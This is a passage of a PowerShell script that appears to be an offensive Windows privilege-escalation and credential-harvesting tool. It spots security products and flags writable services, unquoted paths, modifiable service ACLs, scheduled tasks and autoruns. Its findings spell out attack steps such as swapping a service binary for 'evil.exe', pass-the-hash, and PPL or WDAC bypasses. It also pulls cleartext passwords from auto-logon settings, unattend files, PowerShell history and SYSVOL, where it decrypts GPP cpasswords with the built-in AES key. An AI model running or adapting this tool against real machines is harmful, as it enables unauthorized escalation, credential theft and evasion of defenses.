        if ($wd) { Write-KV 'Defender' ("service state: $($wd.Status)") } else { Write-KV 'Defender' 'not present / not queryable' }
    }

    # Firewall
    $fw = @()
    try { $fw = @(Get-NetFirewallProfile -ErrorAction Stop) } catch { }
    if ($fw.Count -gt 0) {
        $summary = ($fw | ForEach-Object { "$($_.Name)=$($_.Enabled)" }) -join '  '
        Write-KV 'Firewall' $summary
        foreach ($p in $fw) {
            if ($p.Enabled -eq $false) { Add-Finding 'MEDIUM' "Firewall profile disabled: $($p.Name)" 'Inbound/outbound traffic less restricted.' }
        }
    }

    # WSUS
    $wu = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate' -ErrorAction SilentlyContinue
    if ($wu -and $wu.WUServer) {
        Write-KV 'WSUS server' $wu.WUServer
        if ($wu.WUServer -notmatch '(?i)^https://') {
            Add-Finding 'MEDIUM' 'WSUS over plain HTTP' 'If you can MITM the WSUS server, updates can be hijacked (WSUSpect).'
        }
        $au = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU' -ErrorAction SilentlyContinue
        if ($au -and $au.UseWUServer -eq 1) { Write-KV 'WSUS enforced' 'yes' }
    }

    # PowerShell logging
    $sbl = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' -ErrorAction SilentlyContinue
    $tr  = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription' -ErrorAction SilentlyContinue
    Write-KV 'PS scriptblock logging' $(if ($sbl -and $sbl.EnableScriptBlockLogging -eq 1) { 'ENABLED (commands are logged)' } else { 'off' })
    if ($tr -and $tr.EnableTranscripting -eq 1) {
        Write-KV 'PS transcription' ("ENABLED -> output dir: {0}" -f $tr.OutputDirectory)
        Add-Finding 'LOW' 'PowerShell transcription enabled' "Your commands are saved to $($tr.OutputDirectory)."
    }

    # LAPS
    $lapsLegacy = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft Services\AdmPwd' -ErrorAction SilentlyContinue
    $lapsModern = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Policies\LAPS' -ErrorAction SilentlyContinue
    if ($lapsLegacy -or $lapsModern) {
        $state = @()
        if ($lapsLegacy) { $state += 'legacy' }
        if ($lapsModern) { $state += 'Windows LAPS' }
        Write-KV 'LAPS' ($state -join ' + ')
    } else {
        Write-KV 'LAPS' 'not configured'
    }

    # LSASS protection / credential guard / remote UAC
    $lsa = Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' -ErrorAction SilentlyContinue
    if ($lsa) {
        Write-KV 'LSA RunAsPPL' ([string]$lsa.RunAsPPL)
        Write-KV 'Credential Guard' ([string]$lsa.LsaCfgFlags)
        if ($lsa.RunAsPPL -eq 1) {
            Add-Finding 'INFO' 'LSASS is PPL-protected' 'Mimikatz sekurlsa may fail; look for a PPL bypass or another credential source.'
        }
    }
    $sysPol = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' -ErrorAction SilentlyContinue
    if ($sysPol) {
        $latfp = $sysPol.LocalAccountTokenFilterPolicy
        Write-KV 'Remote UAC (LATFP)' ([string]$latfp)
        if ($latfp -eq 1) {
            Add-Finding 'INFO' 'Remote UAC filtering disabled for local admins' 'Local admin accounts can pass-the-hash to admin shares (SMB/WMI).'
        }
    }

    # AppLocker / WDAC presence
    $srp = Test-Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\SrpV2'
    $ci  = Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\CI\Policy' -ErrorAction SilentlyContinue
    if ($srp) { Write-KV 'AppLocker' 'policy present' }
    if ($ci -and $ci.VerifiedAndReputablePolicyState -eq 1) {
        Write-KV 'WDAC' 'enforced'
        Add-Finding 'INFO' 'WDAC is enforced' 'Only signed/trusted binaries run - consider LOLBins.'
    }

    # Hotfixes
    if (-not $script:FastMode) {
        $hf = @()
        try { $hf = @(Get-CimInstance Win32_QuickFixEngineering -ErrorAction Stop) } catch { }
        if ($hf.Count -gt 0) {
            $recent = $hf | Sort-Object -Property @{Expression = { if ($_.InstalledOn) { $_.InstalledOn } else { [datetime]'1900-01-01' } }} -Descending | Select-Object -First 10
            Write-KV 'Hotfixes' ("{0} installed, most recent:" -f $hf.Count)
            foreach ($h in $recent) {
                $d = ''
                if ($h.InstalledOn) { $d = $h.InstalledOn.ToString('yyyy-MM-dd') }
                Write-Line ("     {0,-12} {1}" -f $h.HotFixID, $d)
            }
        }
    }
}

# ---------------------------------------------------------------------------
# Section: Software and processes
# ---------------------------------------------------------------------------
function Invoke-Software {
    Write-Section 'Software and processes'

    Write-Sub 'Installed software'
    $keys = @(
        'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*',
        'HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*',
        'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*'
    )
    $apps = @()
    foreach ($k in $keys) {
        $apps += @(Get-ItemProperty -Path $k -ErrorAction SilentlyContinue)
    }
    $apps = $apps | Where-Object { $_.DisplayName } |
            Where-Object { $_.DisplayName -notmatch '^(?i)(KB\d+|Update for|Security Update|Hotfix|Microsoft \.NET|Microsoft Visual C\+\+)' } |
            Sort-Object DisplayName -Unique

    $risky = '(?i)(java|jre|jdk|tomcat|apache|xampp|wamp|filezilla|openssh|putty|winscp|7-zip|winrar|notepad\+\+|git|python|node\.?js|mysql|mariadb|postgres|jenkins|zabbix|nagios|manageengine|splunk|teamviewer|anydesk|vnc|openvpn|wireshark|sql server|oracle|php|perl|ruby|golang|visual studio code)'
    $flagged = 0
    foreach ($a in $apps) {
        $name = $a.DisplayName
        $ver = ''
        if ($a.DisplayVersion) { $ver = $a.DisplayVersion }
        $pub = ''
        if ($a.Publisher) { $pub = $a.Publisher }
        if ($name.Length -gt 58) { $name = $name.Substring(0, 55) + '...' }
        $mark = ' '
        $color = 'Gray'
        if ($name -match $risky) { $mark = '*'; $color = 'DarkYellow'; $flagged++ }
        Write-Line ("   {0} {1,-58} {2,-16} {3}" -f $mark, $name, $ver, $pub) $color
    }
    Write-Line ("   ({0} packages, * = worth checking version/exploits)" -f $apps.Count) 'DarkGray'

    Write-Sub 'Running processes outside C:\Windows'
    $procs = @()
    try { $procs = @(Get-CimInstance Win32_Process -ErrorAction Stop) } catch { }
    $shown = 0
    $avNames = '(?i)(msmpeng|nissrv|mdm|csfakcon|savservice|avp|avast|avg|kav|mcafee|symantec|sophos|trend|eset|cylance|crowdstrike|sentinel|cb\.exe|carbonblack|elastic|falcon|bdservice|360)'
    foreach ($p in $procs) {
        if (-not $p.ExecutablePath) { continue }
        $exe = Resolve-PathLoose $p.ExecutablePath
        if (-not $exe) { continue }
        if ($exe.StartsWith($env:SystemRoot, [StringComparison]::OrdinalIgnoreCase)) { continue }
        if ($p.Name -match $avNames) {
            Write-Line ("   [AV] {0,-22} {1}" -f $p.Name, $exe) 'Magenta'
            continue
        }
        if ($shown -ge 60) { continue }
        $flag = ''
        $color = 'Gray'
        if (Test-FileWritableCached $exe) { $flag = '  <- WRITABLE'; $color = 'Red' }
        elseif (Test-FileWritableCached (Split-Path -Parent $exe)) { $flag = '  <- dir writable'; $color = 'Yellow' }
        Write-Line ("   {0,-6} {1,-26} {2}{3}" -f $p.ProcessId, $p.Name, $exe, $flag) $color
        if ($flag) {
            Add-Finding 'HIGH' "Writable running executable: $($p.Name)" "$exe (PID $($p.ProcessId)) - replace it and wait for restart."
        }
        $shown++
    }
    if ($shown -eq 0) { Write-Line '   none found' 'DarkGray' }

    Write-Sub 'Process command lines with credentials'
    $cmdHits = 0
    foreach ($p in $procs) {
        if (-not $p.CommandLine) { continue }
        $cl = [string]$p.CommandLine
        if ($cl.Length -gt 500) { $cl = $cl.Substring(0, 500) + '...' }
        $tokens = @($cl -split '\s+')
        $pw = @($tokens | Where-Object { Test-PasswordLikeToken $_ })
        $kw = $cl -match '(?i)(password|passwd|pwd|secret|token|api[_-]?key|connectionstring)'
        if ($pw.Count -eq 0 -and -not $kw) { continue }
        Write-Line ("   {0,-6} {1,-22} {2}" -f $p.ProcessId, $p.Name, $cl) 'DarkYellow'
        foreach ($t in $pw) {
            Add-Finding 'HIGH' "Password-like token in process command line: $($p.Name)" "$t :: $cl"
        }
        if ($pw.Count -eq 0 -and $kw) {
            Add-Finding 'MEDIUM' "Sensitive string in process command line: $($p.Name)" $cl
        }
        $cmdHits++
    }
    if ($cmdHits -eq 0) { Write-Line '   none' 'DarkGray' }
}

# ---------------------------------------------------------------------------
# Section: Services
# ---------------------------------------------------------------------------
function Get-ServiceList {
    $list = [System.Collections.Generic.List[object]]::new()
    $cim = $null
    try { $cim = @(Get-CimInstance Win32_Service -ErrorAction Stop) } catch { }
    if ($cim -and $cim.Count -gt 0) {
        foreach ($s in $cim) {
            $list.Add([pscustomobject]@{
                Name        = $s.Name
                DisplayName = $s.DisplayName
                State       = $s.State
                StartMode   = $s.StartMode
                StartName   = $s.StartName
                PathName    = $s.PathName
                Source      = 'CIM'
            })
        }
        return $list
    }

    $states = @{}
    try { Get-Service -ErrorAction SilentlyContinue | ForEach-Object { $states[$_.Name] = $_.Status.ToString() } } catch { }
    $startMap = @{ 0 = 'Boot'; 1 = 'System'; 2 = 'Auto'; 3 = 'Manual'; 4 = 'Disabled' }
    $root = 'HKLM:\SYSTEM\CurrentControlSet\Services'
    foreach ($item in @(Get-ChildItem $root -ErrorAction SilentlyContinue)) {
        $p = Get-ItemProperty -LiteralPath $item.PSPath -ErrorAction SilentlyContinue
        if ($null -eq $p -or $null -eq $p.Type) { continue }
        $type = [int]$p.Type
        if (($type -band 0x10) -eq 0 -and ($type -band 0x20) -eq 0) { continue }
        $start = ''
        if ($null -ne $p.Start) { $start = $startMap[[int]$p.Start] }
        $list.Add([pscustomobject]@{
            Name        = $item.PSChildName
            DisplayName = $p.DisplayName
            State       = $states[$item.PSChildName]
            StartMode   = $start
            StartName   = $p.ObjectName
            PathName    = $p.ImagePath
            Source      = 'Registry'
        })
    }
    return $list
}

function Invoke-Services {
    Write-Section 'Services'

    $all = Get-ServiceList
    $nonMs = @()
    foreach ($s in $all) {
        $exe = Resolve-PathLoose (Get-ExePath $s.PathName)
        if ($exe -and $exe.StartsWith($env:SystemRoot, [StringComparison]::OrdinalIgnoreCase)) { continue }
        $nonMs += $s
    }

    Write-Line ("  Total services: {0}    non-Microsoft: {1}" -f $all.Count, $nonMs.Count) 'DarkGray'
    Write-Line ''
    Write-Line ("   {0,-26} {1,-8} {2,-8} {3,-20} {4}" -f 'NAME', 'STATE', 'START', 'RUN AS', 'BINARY') 'DarkGray'

    $sddlSupported = $null -ne (Get-Command ConvertFrom-SddlString -ErrorAction SilentlyContinue)
    $checkedSddl = 0

    foreach ($s in ($nonMs | Sort-Object Name)) {
        $runAs = $s.StartName
        if (-not $runAs) { $runAs = 'LocalSystem' }
        $runAsShort = ($runAs -replace '^NT AUTHORITY\\', '')
        $path = $s.PathName
        if (-not $path) { $path = '(no image path)' }
        $display = $path
        if ($display.Length -gt 90) { $display = $display.Substring(0, 87) + '...' }
        Write-Line ("   {0,-26} {1,-8} {2,-8} {3,-20} {4}" -f $s.Name, $s.State, $s.StartMode, $runAsShort, $display)

        $exe = Resolve-PathLoose (Get-ExePath $s.PathName)

        # Writable binary / directory
        if ($exe) {
            $exeExists = Test-Path -LiteralPath $exe
            $exeWritable = $exeExists -and (Test-FileWritableCached $exe)
            if ($exeWritable) {
                Add-Finding 'HIGH' "Writable service binary: $($s.Name)" "$exe (runs as $runAs) -> replace it, then sc stop/start $($s.Name)"
            }
            $dir = Split-Path -Parent $exe
            if (-not $exeWritable -and $dir -and (Test-FileWritableCached $dir)) {
                if ($exeExists) {
                    Add-Finding 'HIGH' "Writable service directory: $($s.Name)" "$dir -> drop a DLL or replace the binary, restart service."
                } else {
                    Add-Finding 'HIGH' "Missing service binary in writable dir: $($s.Name)" "$exe does not exist and $dir is writable -> create it, then sc start $($s.Name)"
                }
            }
        }

        # Unquoted service path
        $cands = Get-UnquotedCandidates $s.PathName
        if ($cands.Count -gt 0) {
            $expl = $null
            foreach ($c in $cands) {
                if (Test-Path -LiteralPath $c.Candidate) {
                    if (Test-FileWritableCached $c.Candidate) { $expl = $c; break }
                } elseif (Test-FileWritableCached $c.Dir) {
                    $expl = $c; break
                }
            }
            if ($expl) {
                Add-Finding 'CRITICAL' "Unquoted service path with writable dir: $($s.Name)" ("Create {0} -> executes as {1}. Full path: {2}" -f $expl.Candidate, $runAs, $s.PathName)
            } else {
                Add-Finding 'MEDIUM' "Unquoted service path: $($s.Name)" ("No writable candidate dir found. Full path: {0}" -f $s.PathName)
            }
        }

        # Writable service registry key
        $regPath = "HKLM:\SYSTEM\CurrentControlSet\Services\$($s.Name)"
        if (Test-RegWritable $regPath) {
            Add-Finding 'HIGH' "Writable service registry key: $($s.Name)" "$regPath -> change ImagePath to your binary, then restart/reboot."
        }

        # Service ACL (SERVICE_CHANGE_CONFIG / WRITE_DAC)
        if (-not $script:FastMode -and $sddlSupported -and $checkedSddl -lt 120 -and $script:Stopwatch.Elapsed.TotalSeconds -lt 40) {
            $checkedSddl++
            $sddl = ''
            try { $sddl = ((& sc.exe sdshow $s.Name 2>$null) | Out-String).Trim() } catch { }
            if ($sddl -and $sddl -match '^D:') {
                try {
                    $sd = ConvertFrom-SddlString -Sddl $sddl
                    foreach ($ace in @($sd.DiscretionaryAcl)) {
                        if ($null -eq $ace) { continue }
                        if ($null -eq $ace.SecurityIdentifier) { continue }
                        $sid = $ace.SecurityIdentifier.Value
                        if (-not (Test-SidApplies $sid)) { continue }
                        $mask = [int64]$ace.AccessMask
                        $canChange = (($mask -band 0x2) -ne 0) -or (($mask -band 0x40000) -ne 0) -or (($mask -band 0x80000) -ne 0) -or (($mask -band 0xF01FF) -eq 0xF01FF) -or (($mask -band 0x10000000) -ne 0) -or (($mask -band 0x40000000) -ne 0)
                        if ($canChange) {
                            Add-Finding 'HIGH' "Service config modifiable by you: $($s.Name)" "ACL lets you change the service config -> sc config $($s.Name) binPath= C:\Temp\evil.exe"
                            break
                        }
                    }
                } catch { }
            }
        }
    }

    if ($nonMs.Count -eq 0) { Write-Line '   (none)' 'DarkGray' }
}

# ---------------------------------------------------------------------------
# Section: Scheduled tasks
# ---------------------------------------------------------------------------
function Invoke-Tasks {
    Write-Section 'Scheduled tasks (non-Microsoft)'

    $tasks = $null
    try { $tasks = @(Get-ScheduledTask -ErrorAction Stop) } catch { }

    $count = 0
    if ($tasks -and $tasks.Count -gt 0) {
        foreach ($t in $tasks) {
            if ($t.TaskPath -like '\Microsoft\*') { continue }
            $acts = @($t.Actions)
            if ($acts.Count -eq 0) { continue }
            $runAs = $t.Principal.UserId
            if (-not $runAs) { $runAs = '(default)' }
            $lvl = $t.Principal.RunLevel
            foreach ($a in $acts) {
                $cmd = $a.Execute
                if (-not $cmd) { continue }
                $argLine = $a.Arguments
                if ($count -ge 120) { break }
                $count++

                $line = "{0}{1}  [{2}]  {3} ({4})  -> {5} {6}" -f $t.TaskPath, $t.TaskName, $t.State, $runAs, $lvl, $cmd, $argLine
                $color = 'Gray'
                $bad = $false

                if ($argLine) {
                    $toks = @($argLine -split '\s+')
                    $pw = @($toks | Where-Object { Test-PasswordLikeToken $_ })
                    $kw = $argLine -match '(?i)(password|passwd|pwd|secret|token|connectionstring)'
                    if ($pw.Count -gt 0 -or $kw) {
                        $color = 'Red'
                        Add-Finding 'HIGH' "Credential-like argument in scheduled task: $($t.TaskPath)$($t.TaskName)" "$argLine"
                    }
                }

                $exe = Resolve-PathLoose $cmd
                if ($exe) {
                    $exeExists = Test-Path -LiteralPath $exe
                    if ($exeExists -and (Test-FileWritableCached $exe)) {
                        $color = 'Red'; $bad = $true
                    } else {
                        $dir = Split-Path -Parent $exe
                        if ($dir -and (Test-FileWritableCached $dir)) { $color = 'Yellow'; $bad = $true }
                    }
                }

                # Script/path in arguments
                if ($argLine) {
                    $m = [regex]::Matches($argLine, '[A-Za-z]:\\[^"\s]+')
                    foreach ($mm in $m) {
                        $candidate = $mm.Value
                        if ($candidate -match '(?i)\.(ps1|bat|cmd|vbs|exe)$' -and (Test-Path -LiteralPath $candidate)) {
                            if (Test-FileWritableCached $candidate) { $color = 'Red'; $bad = $true }
                        }
                    }
                }

                Write-Line ("   " + $line) $color
                if ($bad) {
                    Add-Finding 'HIGH' "Writable scheduled task target: $($t.TaskPath)$($t.TaskName)" "Runs as $runAs ($lvl); replace the target and wait for the trigger."
                }
            }
        }
    } else {
        # Fallback: schtasks CSV
        $rows = @()
        try { $rows = @(schtasks /query /fo CSV /v 2>$null | ConvertFrom-Csv) } catch { }
        foreach ($r in $rows) {
            $tn = $r.TaskName
            if (-not $tn -or $tn -like '\Microsoft\*') { continue }
            $cmd = $r.'Task To Run'
            if (-not $cmd) { continue }
            $runAs = $r.'Run As User'
            if ($count -ge 120) { break }
            $count++
            Write-Line ("   {0}  [{1}]  {2}  -> {3}" -f $tn, $r.'Scheduled Task State', $runAs, $cmd)
            $exe = Resolve-PathLoose (Get-ExePath $cmd)
            if ($exe -and (Test-Path -LiteralPath $exe) -and (Test-FileWritableCached $exe)) {
                Add-Finding 'HIGH' "Writable scheduled task target: $tn" "Runs as $runAs; replace $exe"
            }
        }
    }

    if ($count -eq 0) { Write-Line '   none found' 'DarkGray' }
}

# ---------------------------------------------------------------------------
# Section: Autoruns
# ---------------------------------------------------------------------------
function Invoke-Autoruns {
    Write-Section 'Autoruns and startup'

    $runKeys = @(
        @{ Path = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run';           Label = 'HKLM Run' },
        @{ Path = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce';      Label = 'HKLM RunOnce' },
        @{ Path = 'HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Run';      Label = 'HKLM Run (x86)' },
        @{ Path = 'HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce'; Label = 'HKLM RunOnce (x86)' },
        @{ Path = 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run';           Label = 'HKCU Run' },
        @{ Path = 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce';      Label = 'HKCU RunOnce' }
    )

    $found = 0
    foreach ($rk in $runKeys) {
        $props = Get-ItemProperty -LiteralPath $rk.Path -ErrorAction SilentlyContinue
        if (-not $props) { continue }
        foreach ($prop in $props.PSObject.Properties) {
            if ($prop.Name -like 'PS*') { continue }
            $found++
            $cmd = [string]$prop.Value
            $color = 'Gray'
            $flag = ''
            $exe = Resolve-PathLoose (Get-ExePath $cmd)
            if ($exe -and (Test-Path -LiteralPath $exe) -and (Test-FileWritableCached $exe)) {
                $color = 'Red'; $flag = '  <- WRITABLE'
                Add-Finding 'HIGH' "Writable autorun target: $($prop.Name)" "$($rk.Label): $cmd"
            }
            Write-Line ("   [{0}] {1} = {2}{3}" -f $rk.Label, $prop.Name, $cmd, $flag) $color
        }
    }

    # Winlogon
    $wl = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -ErrorAction SilentlyContinue
    if ($wl) {
        foreach ($n in @('Shell', 'Userinit', 'Taskman', 'AppSetup')) {
            $val = $wl.$n
            if ($val) {
                $found++
                Write-Line ("   [Winlogon] {0} = {1}" -f $n, $val)
            }
        }
        if ($wl.DefaultPassword) {
            Add-Finding 'CRITICAL' 'Auto-logon password stored in Winlogon' "User=$($wl.DefaultUserName) Domain=$($wl.DefaultDomainName) Password=$($wl.DefaultPassword)"
        } elseif ($wl.AutoAdminLogon -eq '1') {
            Add-Finding 'MEDIUM' 'Auto-logon enabled (no password stored in registry)' "User=$($wl.DefaultUserName) Domain=$($wl.DefaultDomainName)"
        }
    }

    # AppInit
    $ai = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows' -ErrorAction SilentlyContinue
    if ($ai -and $ai.AppInit_DLLs) {
        $found++
        Write-Line ("   [AppInit_DLLs] {0}  LoadAppInit={1}" -f $ai.AppInit_DLLs, $ai.LoadAppInit_DLLs)
    }

    # Startup folders
    $startupDirs = @(
        (Join-Path $env:APPDATA 'Microsoft\Windows\Start Menu\Programs\Startup'),
        (Join-Path $env:ProgramData 'Microsoft\Windows\Start Menu\Programs\Startup')
    )
    foreach ($d in $startupDirs) {
        if (-not (Test-Path -LiteralPath $d)) { continue }
        $items = @(Get-ChildItem -LiteralPath $d -Force -ErrorAction SilentlyContinue | Where-Object { $_.Name -ne 'desktop.ini' })
        if ($items.Count -eq 0) { continue }
        Write-Line ("   [Startup] " + $d) 'DarkCyan'
        foreach ($i in $items) {
            $found++
            $color = 'Gray'
            if (Test-FileWritableCached $i.FullName) { $color = 'Red' }
            Write-Line ("      - " + $i.Name) $color
        }
    }

    if ($found -eq 0) { Write-Line '   none found' 'DarkGray' }
}

# ---------------------------------------------------------------------------
# Section: Credentials and secrets
# ---------------------------------------------------------------------------
function Decrypt-GppPassword {
    param([string]$Cpassword)
    $key = [byte[]](0x4e, 0x99, 0x06, 0xe8, 0xfc, 0xb6, 0x6c, 0xc9, 0xfa, 0xf4, 0x93, 0x10, 0x62, 0x0f, 0xfe, 0xe8,
                     0xf4, 0x96, 0xe8, 0x06, 0xcc, 0x05, 0x79, 0x90, 0x20, 0x9b, 0x09, 0xa4, 0x33, 0xb6, 0x6c, 0x1b)
    try {
        $data = [Convert]::FromBase64String($Cpassword)
        $aes = [System.Security.Cryptography.Aes]::Create()
        $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
        $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
        $aes.Key = $key
        $aes.IV = [byte[]]::new(16)
        $dec = $aes.CreateDecryptor()
        $plain = $dec.TransformFinalBlock($data, 0, $data.Length)
        return [Text.Encoding]::UTF8.GetString($plain)
    } catch { return $null }
}

function Get-ProfileDirs {
    $dirs = @()
    $root = 'C:\Users'
    if (Test-Path -LiteralPath $root) {
        foreach ($d in @(Get-ChildItem -LiteralPath $root -Directory -Force -ErrorAction SilentlyContinue)) {
            $dirs += $d.FullName
        }
    }
    if ($env:USERPROFILE -and ($dirs -notcontains $env:USERPROFILE)) { $dirs += $env:USERPROFILE }
    return ($dirs | Select-Object -Unique)
}

function Invoke-Credentials {
    if ($NoSecrets) { return }
    Write-Section 'Credentials and secrets'

    $hits = 0

    # Auto-logon
    $wl = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -ErrorAction SilentlyContinue
    if ($wl -and $wl.DefaultPassword) {
        Write-Sub 'Auto-logon'
        Write-Line ("   User     : {0}\{1}" -f $wl.DefaultDomainName, $wl.DefaultUserName)
        Write-Line ("   Password : {0}" -f $wl.DefaultPassword) 'Red'
        Add-Finding 'CRITICAL' 'Auto-logon credentials in registry' "$($wl.DefaultDomainName)\$($wl.DefaultUserName) : $($wl.DefaultPassword)"
        $hits++
    }

    # Unattend / sysprep
    Write-Sub 'Unattend / sysprep files'
    $unattend = @(
        'C:\unattend.xml', 'C:\unattend.txt', 'C:\autounattend.xml',
        'C:\Windows\Panther\unattend.xml', 'C:\Windows\Panther\Unattend\unattend.xml',
        'C:\Windows\Panther\Unattend.xml',
        'C:\Windows\System32\Sysprep\unattend.xml', 'C:\Windows\System32\Sysprep\Autounattend.xml',
        'C:\Windows\System32\Sysprep\sysprep.inf', 'C:\Windows\System32\Sysprep\sysprep.xml'
    )
    $uFound = $false
    foreach ($u in $unattend) {
        if (-not (Test-Path -LiteralPath $u)) { continue }
        $uFound = $true
        $content = Get-Content -LiteralPath $u -Raw -ErrorAction SilentlyContinue
        if (-not $content) { continue }
        Write-Line ("   " + $u) 'Yellow'
        $m = [regex]::Matches($content, '(?is)<(?:Admin)?Password>\s*<Value>([^<]+)</Value>')
        if ($m.Count -gt 0) {
            foreach ($mm in $m) {
                Write-Line ("      Password: " + $mm.Groups[1].Value) 'Red'
                Add-Finding 'CRITICAL' "Password in unattend file: $u" $mm.Groups[1].Value
                $hits++
            }
        }
        $m2 = [regex]::Matches($content, '(?im)^\s*(?:Admin)?Password\s*=\s*(.+)$')
        foreach ($mm in $m2) {
            Write-Line ("      Password: " + $mm.Groups[1].Value.Trim()) 'Red'
            Add-Finding 'CRITICAL' "Password in sysprep file: $u" $mm.Groups[1].Value.Trim()
            $hits++
        }
    }
    if (-not $uFound) { Write-Line '   none found' 'DarkGray' }

    # GPP / SYSVOL
    if ($env:USERDNSDOMAIN) {
        Write-Sub 'Group Policy Preferences (SYSVOL)'
        $sysvol = "\\$env:USERDNSDOMAIN\SYSVOL\$env:USERDNSDOMAIN\Policies"
        if (Test-Path -LiteralPath $sysvol) {
            $xmls = @(Get-ChildItem -LiteralPath $sysvol -Recurse -Include 'Groups.xml', 'Services.xml', 'ScheduledTasks.xml', 'Drives.xml', 'DataSources.xml' -File -ErrorAction SilentlyContinue)
            $gpp = $false
            foreach ($x in $xmls) {
                $c = Get-Content -LiteralPath $x.FullName -Raw -ErrorAction SilentlyContinue
                if ($c -match 'cpassword="([^"]+)"') {
                    $gpp = $true
                    $enc = $matches[1]
                    $dec = Decrypt-GppPassword $enc
                    Write-Line ("   " + $x.FullName) 'Yellow'
                    if ($dec) { Write-Line ("      cpassword -> " + $dec) 'Red' }
                    else { Write-Line ("      cpassword (encrypted) -> " + $enc) 'Red' }
                    Add-Finding 'CRITICAL' "GPP cpassword in $($x.Name)" $(if ($dec) { "Cleartext: $dec" } else { "Encrypted: $enc" })
                    $hits++
                }
            }
            if (-not $gpp) { Write-Line '   no cpassword entries found' 'DarkGray' }
        } else {
            Write-Line '   SYSVOL not reachable' 'DarkGray'
        }
    }

    # PowerShell history
    Write-Sub 'PowerShell history'
    $histPaths = @()
    foreach ($p in (Get-ProfileDirs)) {
        $histPaths += (Join-Path $p 'AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt')
    }
    try {
        $opt = Get-PSReadlineOption -ErrorAction Stop
        if ($opt.HistorySavePath) { $histPaths += $opt.HistorySavePath }
    } catch { }
    $histPaths = $histPaths | Select-Object -Unique
    $histFound = $false
    foreach ($hp in $histPaths) {
        if (-not (Test-Path -LiteralPath $hp)) { continue }
        $histFound = $true
        Write-Line ("   " + $hp) 'Yellow'
        $lines = @(Get-Content -LiteralPath $hp -ErrorAction SilentlyContinue)
        $shown = 0
        $histHits = 0
        foreach ($l in $lines) {
            if ([string]::IsNullOrWhiteSpace($l)) { continue }
            $tokens = @($l -split '\s+')
            $pw = @($tokens | Where-Object { Test-PasswordLikeToken $_ })
            $hashes = @($tokens | Where-Object { $_ -match '^[0-9a-fA-F]{32}$' })
            $kw = $l -match '(?i)(password|passwd|pwd|cred|secret|token|net user|runas|cmdkey|/user:|\s-p\s)'
            $exe = $l -match '(?i)\.(exe|bat|cmd|ps1)\b'
            if (($pw.Count -eq 0) -and ($hashes.Count -eq 0) -and (-not $kw) -and (-not $exe)) { continue }
            if ($shown -lt 80) {
                Write-Line ("      " + $l.Trim()) 'DarkYellow'
                $shown++
            }
            foreach ($t in $pw) {
                Add-Finding 'HIGH' 'Possible password in PowerShell history' "$hp :: $($l.Trim()) :: token=$t"
                $hits++
                $histHits++
            }
            foreach ($h in $hashes) {
                Add-Finding 'HIGH' 'Possible NTLM/MD5 hash in PowerShell history' "$hp :: $($l.Trim()) :: hash=$h"
                $hits++
                $histHits++
            }
            if ($pw.Count -eq 0 -and $kw) {
                Add-Finding 'MEDIUM' 'Sensitive command in PowerShell history' "$hp :: $($l.Trim())"
                $hits++
                $histHits++
            }
        }
        if ($shown -ge 80) { Write-Line ('      ... history truncated (first 80 interesting lines per profile)') 'DarkGray' }
        if ($histHits -gt 0) { Write-Line ("      --> {0} hit(s) in this history file" -f $histHits) 'DarkGray' }
    }
    if (-not $histFound) { Write-Line '   none found' 'DarkGray' }

    $gh = @(Get-History -ErrorAction SilentlyContinue)
    if ($gh.Count -gt 0) {
        Write-Line '   current session history:' 'DarkGray'
        foreach ($h in ($gh | Select-Object -Last 20)) { Write-Line ("      " + $h.CommandLine) 'DarkGray' }
    }

    if ($script:FullMode) {
        Write-Sub 'PowerShell operational log (event 4104)'
        $ev = @()
        try {
            $ev = @(Get-WinEvent -FilterHashtable @{ LogName = 'Microsoft-Windows-PowerShell/Operational'; Id = 4104 } -MaxEvents 40 -ErrorAction Stop)
        } catch { }
        if ($ev.Count -eq 0) {
            Write-Line '   not readable / empty (needs admin)' 'DarkGray'
        } else {
            $foundEv = 0
            foreach ($e in $ev) {
                $hit = ($e.Message -split "`n" | Where-Object { $_ -match '(?i)(password|passwd|pwd|net user|runas|cmdkey|secret)' } | Select-Object -First 1)
                if ($hit) {
                    Write-Line ("   " + $hit.Trim()) 'DarkYellow'
                    $foundEv++
                    if ($foundEv -ge 8) { break }
                }
            }
            if ($foundEv -gt 0) {
                Add-Finding 'MEDIUM' 'Sensitive commands in PowerShell operational log' 'Previous admin activity may leak credentials.'
            } else {
                Write-Line '   no sensitive command lines found' 'DarkGray'
            }
        }
    }

    # Credential Manager
    Write-Sub 'Credential Manager (cmdkey)'
    $ck = @()
    try { $ck = @(& cmdkey /list 2>$null) } catch { }
    $ckLines = $ck | Where-Object { $_ -match '(?i)^\s*(Target|User|Type):' }
    if ($ckLines.Count -gt 0) {
        foreach ($l in $ckLines) { Write-Line ("   " + $l.Trim()) 'Yellow' }
